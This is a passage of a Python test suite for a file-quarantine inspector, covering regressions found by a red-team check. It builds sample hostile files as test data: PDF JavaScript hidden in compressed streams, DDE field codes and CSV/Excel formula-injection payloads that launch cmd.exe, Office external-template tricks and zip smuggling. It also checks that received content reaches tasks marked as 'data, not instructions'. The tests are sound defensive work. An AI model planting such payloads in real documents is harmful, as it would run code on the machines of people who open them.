          r.stdout + r.stderr)
    r = org("turtle", "received", "use", str(rid), "--json", "--", "Summarise", "--this", "please")
    j = js(r)
    check("cli: use gives it to a task in safe mode", r.returncode == 0 and j.get("safe_mode") is True
          and Path(j.get("path", "/nope")).is_file(), r.stdout + r.stderr)
    t = js(org("turtle", "taint", "--json"))
    names = json.dumps(t)
    check("cli: the root is in safe mode, saying why", "root" in names and "linked turtle" in names, t)
    q = org("turtle", "queue", "--json")
    check("cli: the task is queued with the whole message and the note",
          "Summarise --this please" in q.stdout and "data, not instructions" in q.stdout, q.stdout[-800:])
    r = org("turtle", "received", "delete", str(rid), "--json")
    check("cli: the person deletes it", r.returncode == 0 and js(org("turtle", "received", "--json"))["items"] == [])


def redteam_020_test4() -> None:
    """Regressions for the independent red-team check of test.4 (reports/CHECK_020_TEST4_M2.md)."""
    import zlib
    import quarantine as Q
    d = W / "rt"
    d.mkdir()

    def verdict(p, declared):
        try:
            return Q.inspect(p, declared, Path(p).name)
        except Q.Refused as e:
            return "refused: " + str(e)
    # M1 PDF script hidden in a compressed object stream
    body = zlib.compress(b"1 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj")
    pdf = (b"%PDF-1.7\n5 0 obj << /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length " + str(len(body)).encode()
           + b" >>\nstream\n" + body + b"\nendstream\nendobj\n%%EOF\n")
    v = verdict(mk(d / "objstm.pdf", pdf), "document")
    check("red-team M1: PDF script inside a compressed object stream is refused", "runs script" in str(v), v)
    body = zlib.compress(b"<< /Type /Filespec /EF << /F 7 0 R >> /EmbeddedFile 1 >>")
    pdf = (b"%PDF-1.7\n5 0 obj << /Filter /FlateDecode >>\nstream\n" + body + b"\nendstream\nendobj\n")
    v = verdict(mk(d / "ef2.pdf", pdf), "document")
    check("red-team M1: embedded files inside a compressed stream are refused", "files inside" in str(v), v)
    pdf = b"%PDF-1.7\n5 0 obj << /Type /ObjStm /Filter /FlateDecode >>\nstream\nNOT-DEFLATE\nendstream\n"
    v = verdict(mk(d / "bad_objstm.pdf", pdf), "document")
    check("red-team M1: an object stream that cannot be decoded is refused", "cannot check" in str(v), v)
    # M2 XML tricks in Office link lists and content types
    tmpl = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="r1" Target="a>b" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
            'relationships/attachedTemplate" TargetMode="External"/></Relationships>')
    v = verdict(docx(d / "gt.docx", {"word/_rels/settings.xml.rels": tmpl}), "document")
    check("red-team M2: a '>' inside an attribute does not hide an outside template", str(v).startswith("refused"), v)
    ent = HYPER.replace("hyperlink", "image").replace('TargetMode="External"', 'TargetMode="&#69;xternal"')
    v = verdict(docx(d / "ent.docx", {"word/_rels/document.xml.rels": ent}), "document")
    check("red-team M2: a character reference (&#69;xternal) does not hide an outside picture",
          "outside itself" in str(v), v)
    ct = CT_DOCX.replace("document.main+xml", "document.&#109;acroEnabled.main+xml")
    v = verdict(docx(d / "ctent.docx", ct=ct), "document")
    check("red-team M2: an encoded macro content type is still refused", "macros" in str(v), v)
    dt = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e "External">]>' + RELS[len('<?xml version="1.0"?>'):]
    v = verdict(docx(d / "doctype.docx", {"_rels/.rels": dt}), "document")
    check("red-team M2: entity declarations in a part are refused", "document type" in str(v), v)
    af = HYPER.replace("hyperlink", "aFChunk").replace(' TargetMode="External"', "")
    v = verdict(docx(d / "af.docx", {"word/_rels/document.xml.rels": af, "word/x.htm": "<html><script>1</script>"}),
                "document")
    check("red-team minor: embedded HTML chunks (aFChunk) are refused", str(v).startswith("refused"), v)
    dde = ('<w:document xmlns:w="w"><w:body><w:p><w:r><w:instrText> DDEAUTO c:\\windows\\cmd.exe "/c calc"'
           '</w:instrText></w:r></w:p></w:body></w:document>')
    v = verdict(docx(d / "dde.docx", {"word/document.xml": dde}), "document")
    check("red-team minor: DDE field codes in a document are refused", "field codes" in str(v), v)
    # B1 reader errors are refusals, never crashes; nothing left behind; bytes counted
    p = docx(d / "nonflag.docx")
    raw = bytearray(p.read_bytes())
    for k in range(2):                                 # rename a .rels part to a non-ASCII name, no UTF-8 flag
        i = raw.find(b"word/_rels/document.xml.rels")
        raw[i:i + 28] = "word/_rels/docum\u00e9nt.xml.r".encode()[:28].ljust(28, b"s")
    mk(p, bytes(raw))
    v = verdict(p, "document")
    check("red-team B1: a part name the zip reader decodes differently does not crash", isinstance(v, (dict, str)), v)
    p = docx(d / "zerr.docx", {"word/media/big.xml": b"A" * 20000})
    raw = bytearray(p.read_bytes())
    i = raw.find(b"word/media/big.xml") + len(b"word/media/big.xml")
    raw[i + 2:i + 12] = b"\xff" * 10                    # damage the compressed bytes of that part
    mk(p, bytes(raw))
    sd = W / "rtst" / "org9" / "turtle"
    sd.mkdir(parents=True)
    r = Q.receive(sd, p, link="Z", name="Z", fingerprint=FP, declared="document", title="z")
    leftover = list((Q.qdir(sd) / "incoming").iterdir())
    links = json.loads((Q.qdir(sd) / "links.json").read_text())
    check("red-team B1: a damaged Office file is a counted refusal, nothing left in incoming/",
          isinstance(r, dict) and leftover == [] and links["Z"]["bytes"] > 0
          and (r.get("ok") is False or r.get("ok") is True), (r, leftover, links))
    stale = Q.qdir(sd) / "incoming" / "stale"
    stale.write_bytes(b"x" * 100)
    os.utime(stale, (1, 1))                            # older than any check in progress
    Q.receive(sd, mk(d / "ok.png", b"\x89PNG\r\n\x1a\n" + b"\0" * 50), link="Z", name="Z", fingerprint=FP,
              declared="image", title="p")
    check("red-team B1: a copy left behind by a crash is cleared on the next receive", not stale.exists())
    # zip reader disagreement
    good = docx(d / "zg.docx").read_bytes()
    v = verdict(mk(d / "trail.docx", good + b"TRAILING"), "document")
    check("red-team minor: data after the zip index is refused", str(v).startswith("refused"), v)
    raw = bytearray(good)
    i = raw.find(b"PK\x03\x04", 4)
    v = verdict(mk(d / "gap.docx", bytes(raw[:i]) + b"GAPGAPGAP" + bytes(raw[i:])), "document")
    check("red-team minor: data hidden between parts is refused", str(v).startswith("refused"), v)
    raw = bytearray(good)
    i = raw.find(b"[Content_Types].xml")             # the local header's copy of the first name
    raw[i:i + 3] = b"[Cx"
    v = verdict(mk(d / "lname.docx", bytes(raw)), "document")
    check("red-team minor: a local name that differs from the index is refused", str(v).startswith("refused"), v)
    # late web page inside a picture
    v = verdict(mk(d / "late.jpg", b"\xff\xd8\xff\xe0" + b"\0" * 70000 + b"<script>x</script>"), "image")
    check("red-team minor: a web page beyond the first 64 KB of a picture is refused", "web page" in str(v), v)
    # M3 inert pass uses the spreadsheet's separator
    out = Q.inert_csv(b"name;value\nx;=cmd|' /C calc'!A0\ny; +1+cmd|' /C x'!A0\nz;-5\n", ",")
    check("red-team M3: ';'-separated formulas (and ones after a space) are made inert; -5 stays a number",
          b";'=cmd" in out and b"; '+1+cmd" in out and b"z;-5" in out, out)
    out = Q.inert_csv(b"a,b;c;d\nx,=cmd|' /C calc'!A0;y\n")
    check("recheck M3: an ambiguous file is inert whichever separator is picked", b",'=cmd" in out, out)
    out = Q.inert_csv(b'sep="\nx,=1+1\n')
    check("recheck N5: a broken sep= line does not stop the save", b",'=1+1" in out, out)
    out = Q.inert_csv(b"sep=|\na|=1+1\n", ",")
    check("red-team M3: an Excel 'sep=' line picks the separator", out.startswith(b"sep=|") and b"|'=1+1" in out, out)
    # recheck N1: every real Office file has a core-properties relationship (".../package/2006/...")
    core = RELS.replace("</Relationships>", '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/'
                        '2006/relationships/metadata/core-properties" Target="docProps/core.xml"/></Relationships>')
    v = verdict(docx(d / "real.docx", {"_rels/.rels": core, "docProps/core.xml": "<cp:coreProperties xmlns:cp='c'/>",
                                       "word/document.xml": '<w:document xmlns:w="w"><w:body><w:p><w:r><w:fldChar/>'
                                       '<w:instrText> TOC \\o "1-3" </w:instrText><w:fldChar/></w:r><w:r><w:t>Click '
                                       'the link below. Import duties apply.</w:t></w:r></w:p></w:body></w:document>'}),
                "document")
    check("recheck N1/N4: a normal Word file (core properties, TOC field, 'link'/'import' in its text) comes in",
          v == {"kind": "document", "ext": "docx"}, v)
    split = ('<w:document xmlns:w="w"><w:body><w:p><w:r><w:fldChar w:fldCharType="begin"/><w:instrText>DD'
             '</w:instrText></w:r><w:r><w:instrText>EAUTO c:\\x.exe</w:instrText><w:fldChar w:fldCharType="end"/>'
             '</w:r></w:p></w:body></w:document>')
    v = verdict(docx(d / "split.docx", {"word/document.xml": split}), "document")
    check("recheck N3: a DDE instruction split across runs is refused", "field codes" in str(v), v)
    ref = split.replace("<w:instrText>DD</w:instrText>", "<w:instrText>&#68;D</w:instrText>")
    v = verdict(docx(d / "split2.docx", {"word/document.xml": ref}), "document")
    check("recheck N3: ... also when written with a character reference", "field codes" in str(v), v)
    loose = split.replace(' w:fldCharType="begin"', "").replace(' w:fldCharType="end"', "")
    v = verdict(docx(d / "loose.docx", {"word/document.xml": loose}), "document")
    check("recheck N3: ... and as loose runs without field markers", "field codes" in str(v), v)
    nest = ('<w:document xmlns:w="w"><w:body><w:p><w:r><w:fldChar w:fldCharType="begin"/><w:instrText>DD</w:instrText>'
            '<w:fldChar w:fldCharType="begin"/><w:instrText>IF 1 = 1 "" ""</w:instrText><w:fldChar w:fldCharType="end"/>'
            '<w:instrText>EAUTO c:\\x.exe</w:instrText><w:fldChar w:fldCharType="end"/></w:r></w:p></w:body>'
            '</w:document>')
    v = verdict(docx(d / "nest.docx", {"word/document.xml": nest}), "document")
    check("recheck2 F5: a DDE instruction split around a nested field is refused", "field codes" in str(v), v)
    hdr = docx(d / "hdr.docx", {"word/header7.dat": split})
    v = verdict(hdr, "document")
    check("recheck2 F5: field codes in a part with an unusual name are still read", "field codes" in str(v), v)
    ok_fields = ('<w:document xmlns:w="w"><w:body><w:p><w:r><w:fldChar w:fldCharType="begin"/><w:instrText> HYPERLINK '
                 '"mailto:quote@example.com?subject=import" </w:instrText><w:fldChar w:fldCharType="separate"/><w:t>mail'
                 '</w:t><w:fldChar w:fldCharType="end"/></w:r><w:fldSimple w:instr=" MERGEFIELD Quote "/><w:fldSimple '
                 'w:instr=" REF Link "/></w:p></w:body></w:document>')
    v = verdict(docx(d / "okf.docx", {"word/document.xml": ok_fields}), "document")
    check("recheck2 F3: ordinary fields (HYPERLINK mailto with 'import', MERGEFIELD Quote, REF Link) come in",
          v == {"kind": "document", "ext": "docx"}, v)
    chart = docx(d / "chart.docx", {"word/embeddings/Microsoft_Excel_Worksheet.xlsx": b"PK\x03\x04 data",
                                    "word/charts/_rels/chart1.xml.rels": HYPER.replace(
                                        "hyperlink", "package").replace(' TargetMode="External"', "").replace(
                                        "https://example.org/", "../embeddings/Microsoft_Excel_Worksheet.xlsx"),
                                    "word/charts/chart1.xml": "<c:chartSpace xmlns:c='c'/>"})
    v = verdict(chart, "document")
    check("recheck2 F4: a document with a native chart (its data workbook embedded) comes in",
          v == {"kind": "document", "ext": "docx"}, v)
    pdf = b"%PDF-1.4\n1 0 obj << /Length 9 >>\nstream\n" + bytes(range(256)) * 4000 + b"/js /xfa\nendstream\n"
    v = verdict(mk(d / "photo.pdf", pdf), "document")
    check("recheck2 F1a: picture/font bytes that happen to contain '/js' or '/xfa' do not refuse a real PDF",
          v == {"kind": "document", "ext": "pdf"}, v)
    ct = CT_DOCX.replace("</Types>", '<Default Extension="bin" ContentType="application/vnd.ms-excel.sheet.'
                         'macroEnabled.main"/></Types>')
    v = verdict(docx(d / "sheetjs.docx", ct=ct), "document")
    check("recheck2 F2: an unused macro content type (SheetJS) does not refuse the file",
          v == {"kind": "document", "ext": "docx"}, v)
    out = Q.inert_csv(b"a,b\rx,=cmd|' /C calc'!A0\r")
    check("recheck2 F7: CR-only line ends: formulas still made inert", b",'=cmd" in out, out)
    sheet = ('<worksheet xmlns="s"><sheetData><row><c><f>HYPERLINK("https://x","Link to site")</f></c><c><f>Import!B2'
             '</f></c></row></sheetData></worksheet>')
    xl = {"[Content_Types].xml": CT_DOCX, "_rels/.rels": core, "xl/workbook.xml": "<w/>", "xl/worksheets/s1.xml": sheet}
    v = verdict(office(d / "ok2.xlsx", xl), "table")
    check("recheck N4: ordinary formulas (HYPERLINK, a sheet named Import) come in", v == {"kind": "table",
                                                                                          "ext": "xlsx"}, v)
    xl["xl/worksheets/s1.xml"] = sheet.replace("Import!B2", "cmd|' /C calc'!A0")
    v = verdict(office(d / "dde.xlsx", xl), "table")
    check("recheck N3: a spreadsheet formula that starts another program (DDE) is refused", "programs" in str(v), v)
    # offer id and refusal log
    sd2 = W / "rtst2" / "orgA" / "turtle"
    sd2.mkdir(parents=True)
    Q.receive(sd2, d / "ok.png", link="O", name="O", fingerprint=FP, declared="image", title="t", offer_id="IGNORE-ME")
    check("red-team minor: the sender's offer id is not in the task-readable ledger",
          "IGNORE-ME" not in (sd2 / "artifact_ledger.jsonl").read_text()
          and Q.overview(sd2)["items"][0].get("offer_id") == "IGNORE-ME")
    old = Q.REFUSED_LOG_MAX, Q.REFUSED_KEEP, Q.REFUSALS_PAUSE
    Q.REFUSED_LOG_MAX, Q.REFUSED_KEEP, Q.REFUSALS_PAUSE = 2000, 5, 10 ** 6
    exe = mk(d / "e.bin", b"\x7fELF" + b"\0" * 10)
    for k in range(40):
        Q.receive(sd2, exe, link="R", name="R", fingerprint=FP, declared="document", title="x" * 40)
    n = len((Q.qdir(sd2) / "refused.jsonl").read_text().splitlines())
    Q.REFUSED_LOG_MAX, Q.REFUSED_KEEP, Q.REFUSALS_PAUSE = old
    check("red-team minor: the refusal log stays bounded", n <= 40 and (Q.qdir(sd2) / "refused.jsonl").stat().st_size
          < 4000, n)


def main() -> int:
    inspector()
    store()
    person_acts()
    profile()
    redteam_020_test4()
    cli()
    print(f"{N - len(FAILS)}/{N} passed")
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
